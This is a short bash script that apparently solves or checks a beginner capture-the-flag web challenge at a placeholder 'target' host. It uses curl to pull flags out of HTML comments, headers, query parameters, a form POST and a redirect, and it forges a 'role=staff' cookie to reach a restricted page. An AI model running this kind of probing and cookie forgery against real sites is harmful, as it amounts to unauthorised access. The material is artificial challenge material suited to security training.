T=http://target
flag() { grep -o 'FLAG{[0-9a-f]*}'; }
echo "status=$(curl -s -o /dev/null -w '%{http_code}' $T/nothing)"
echo "comment=$(curl -s $T/ | grep '<!--' | flag)"
echo "header=$(curl -si $T/ | grep -i '^x-station-note' | flag)"
for d in monday tuesday wednesday thursday friday saturday sunday; do
  f=$(curl -s "$T/forecast?day=$d" | flag); [ -n "$f" ] && echo "query=$f"
done
word=$(curl -s $T/door | grep -o '<b>[a-z]*</b>' | sed 's/<[^>]*>//g')
echo "post=$(curl -s -d "word=$word" $T/door | flag)"
curl -s -d word=wrong $T/door | grep -q FLAG && echo "the door opens with any word" >&2
curl -si $T/lounge | grep -qi 'set-cookie: role=guest' || echo "the lounge gives no cookie" >&2
echo "cookie=$(curl -s -b role=staff $T/lounge | flag)"
curl -s $T/old-news | grep -q . && echo "old-news is not empty" >&2
echo "redirect=$(curl -sL $T/old-news | flag)"
